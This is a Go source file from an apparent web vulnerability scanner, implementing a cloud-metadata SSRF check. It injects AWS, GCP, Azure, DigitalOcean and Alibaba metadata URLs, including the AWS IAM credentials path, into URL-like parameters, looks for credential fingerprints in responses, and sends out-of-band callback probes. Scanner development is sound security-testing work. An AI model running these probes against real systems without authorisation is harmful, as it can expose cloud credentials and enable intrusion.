// tachyon/internal/checks/ssrf_metadata.go
//
// SS-001 — Cloud Metadata SSRF.
//
// Probes URL-fetcher parameters with cloud instance-metadata URLs
// and looks for provider-specific fingerprints in the response body.
// A hit confirms the server-side fetcher will resolve arbitrary URLs,
// and — critically — that the cloud metadata service is reachable
// from the app's network context.
//
// Providers covered:
//
//   AWS IMDSv1     http://169.254.169.254/latest/meta-data/
//   GCP            http://metadata.google.internal/computeMetadata/v1/
//                  (also 169.254.169.254/computeMetadata/v1/)
//   Azure          http://169.254.169.254/metadata/instance
//                  (requires header, we still try for fingerprint echo)
//   DigitalOcean   http://169.254.169.254/metadata/v1/
//   Alibaba        http://100.100.100.200/latest/meta-data/
//
// Parameter targeting: we bias toward names that clearly indicate a
// URL-fetching context (url, fetch, proxy, redirect, image, avatar,
// callback, webhook, ...), then fall back to other attack params.
// This mirrors how OpenRedirect prioritises its param list.

package checks

import (
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"

	"github.com/Zer0Daemon/tachyon/internal/engine"
	"github.com/Zer0Daemon/tachyon/internal/httpx"
	"github.com/Zer0Daemon/tachyon/internal/oob"
	"github.com/Zer0Daemon/tachyon/types"
)

type SSRFMetadata struct{}

func NewSSRFMetadata() *SSRFMetadata { return &SSRFMetadata{} }

func (s *SSRFMetadata) ID() string          { return "SS-001" }
func (s *SSRFMetadata) Name() string        { return "Cloud Metadata SSRF" }
func (s *SSRFMetadata) Description() string { return "Probes URL-fetcher params for cloud metadata access" }

type metadataProbe struct {
	provider    string
	url         string
	fingerprint []string // any match in body confirms
}

// Each probe's fingerprints are drawn from real metadata responses —
// generic enough to survive API version drift but specific enough to
// avoid false positives on the target's own error pages.
var metadataProbes = []metadataProbe{
	{"aws", "http://169.254.169.254/latest/meta-data/",
		[]string{"ami-id", "instance-id", "instance-type", "iam/", "hostname\n"}},
	{"aws-iam", "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		[]string{"AccessKeyId", "SecretAccessKey", "Token"}},
	{"gcp", "http://metadata.google.internal/computeMetadata/v1/",
		[]string{"computeMetadata", "project-id", "instance/"}},
	{"gcp-numeric", "http://169.254.169.254/computeMetadata/v1/",
		[]string{"computeMetadata", "project-id", "instance/"}},
	{"azure", "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
		[]string{"compute", "azEnvironment", "vmId", "subscriptionId"}},
	{"digitalocean", "http://169.254.169.254/metadata/v1/",
		[]string{"droplet_id", "region", "interfaces/"}},
	{"alibaba", "http://100.100.100.200/latest/meta-data/",
		[]string{"instance-id", "region-id", "zone-id"}},
}

// fireOOB injects http://<oob-domain>/ into each candidate fetcher param
// and fires a single GET. If the backend fetcher resolves our URL, the
// OOB provider sees a DNS or HTTP interaction and the scanner raises
// OOB-001 asynchronously.
func (s *SSRFMetadata) fireOOB(ctx context.Context, client *httpx.Client, base *url.URL, params []string) {
	provider := client.OOB()
	if provider == nil || !provider.Enabled() {
		return
	}
	for _, param := range params {
		if ctx.Err() != nil {
			return
		}
		payload, ok := oob.MintFor(provider, oob.Context{
			CheckID: "SS-001",
			URL:     base.String(),
			Method:  http.MethodGet,
			Param:   param,
		})
		if !ok {
			return
		}
		u := *base
		q := u.Query()
		q.Set(param, payload.URL)
		q.Set("_tachyon", randomHex(6))
		u.RawQuery = q.Encode()
		_, _ = client.Get(ctx, u.String())
	}
}

// stripReflectedSSRFPayload removes every reasonable rendering of the
// injected URL from `body` so that fingerprint matching only sees
// content the server actually fetched. Without this, the bare echo
// of the URL in HTML (or JSON, or an error page) trivially matches
// fingerprints like `computeMetadata` that are substrings of the URL
// itself.
//
// We strip:
//   - the raw URL
//   - URL-decoded form (browsers/servers may decode before reflecting)
//   - just the host
//   - just the path component
//
// All variants applied; no-op when the substring isn't present.
func stripReflectedSSRFPayload(body, injected, paramName string) string {
	cleaned := body
	cleaned = strings.ReplaceAll(cleaned, injected, "")
	if dec, err := url.QueryUnescape(injected); err == nil && dec != injected {
		cleaned = strings.ReplaceAll(cleaned, dec, "")
	}
	if u, err := url.Parse(injected); err == nil {
		if u.Host != "" {
			cleaned = strings.ReplaceAll(cleaned, u.Host, "")
		}
		if u.Path != "" && u.Path != "/" {
			cleaned = strings.ReplaceAll(cleaned, u.Path, "")
		}
	}
	_ = paramName // reserved for param-aware redaction if needed
	return cleaned
}

func paramSuggestsFetcher(name string) bool {
	lower := strings.ToLower(name)
	for _, hint := range []string{
		"url", "uri", "path", "src", "source", "dest", "target", "host",
		"fetch", "proxy", "redirect", "forward", "callback", "webhook",
		"image", "img", "avatar", "photo", "picture", "thumbnail",
		"feed", "rss", "xml", "file", "link", "load", "import",
	} {
		if lower == hint || strings.Contains(lower, hint) {
			return true
		}
	}
	return false
}

func (s *SSRFMetadata) Run(ctx context.Context, client *httpx.Client, ep engine.Endpoint) ([]types.Finding, []engine.Endpoint, error) {
	base, err := url.Parse(ep.URL)
	if err != nil {
		return nil, nil, nil
	}

	all := ExtractParams(base)
	// Prioritise URL-fetcher-looking params. Fetcher-shaped names are
	// the only ones that plausibly reach a server-side URL loader, so
	// we try them first and let the rest fill remaining budget.
	params := make([]Param, 0, len(all))
	var trailing []Param
	for _, p := range all {
		if paramSuggestsFetcher(p.Name) {
			params = append(params, p)
		} else {
			trailing = append(trailing, p)
		}
	}
	params = append(params, trailing...)

	names := make([]string, 0, len(params))
	for _, p := range params {
		names = append(names, p.Name)
	}

	// Fire OOB probes first. A server-side fetcher that refuses to resolve
	// 169.254.169.254 (e.g. because the metadata IP is firewalled) still
	// resolves arbitrary public domains — that alone is SSRF and the OOB
	// callback proves it.
	s.fireOOB(ctx, client, base, names)

	var findings []types.Finding
	for _, p := range params {
		for _, probe := range metadataProbes {
			if ctx.Err() != nil {
				return findings, nil, nil
			}

			u := *base
			q := u.Query()
			q.Set(p.Name, probe.url)
			q.Set("_tachyon", randomHex(6))
			u.RawQuery = q.Encode()

			rsp, err := client.Get(ctx, u.String())
			if err != nil || rsp == nil {
				continue
			}
			// Reflection guard: if the metadata URL is echoed in the
			// body (params reflected into HTML, error pages, JSON),
			// substrings of the URL — `computeMetadata`, `instance/`,
			// `iam/` — match for trivial reasons. Strip every variant
			// of the injected URL before fingerprint matching so only
			// content the server fetched can satisfy a probe.
			body := stripReflectedSSRFPayload(string(rsp.Body), probe.url, p.Name)
			hit := ""
			for _, fp := range probe.fingerprint {
				if strings.Contains(body, fp) {
					hit = fp
					break
				}
			}
			if hit == "" {
				continue
			}

			findings = append(findings, types.Finding{
				VulnerabilityID: "SS-001",
				Severity:        "CRITICAL",
				Description:     fmt.Sprintf("SSRF to %s metadata service at %s (param=%s)", probe.provider, ep.URL, p.Name),
				Remediation:     "Validate URLs supplied to server-side fetchers against an allow-list of approved hosts. Block the cloud metadata IP ranges (169.254.169.254, 100.100.100.200, fd00:ec2::254) at the app layer. On AWS, migrate to IMDSv2 which requires a session token and is resistant to SSRF. Run fetchers in a network namespace that has no route to the metadata service.",
				Request:         types.ScanRequest{URL: u.String(), Method: http.MethodGet, InjectedParam: p.Name},
				HTTPResponse:    rsp.Body,
				Verification: types.Verification{
					Status:     "verified",
					Confidence: 0.97,
					Method:     "fingerprint-in-response",
				},
				Evidence: []types.Evidence{{
					Step:       "trigger",
					Title:      "Metadata fingerprint observed",
					URL:        u.String(),
					StatusCode: rsp.StatusCode,
					Snippet:    snippetPrefix(body, 200),
					Notes:      fmt.Sprintf("provider=%s param=%s matched_fingerprint=%q", probe.provider, p.Name, hit),
				}},
			})
			return findings, nil, nil // stop on first hit for this endpoint
		}
	}
	return findings, nil, nil
}
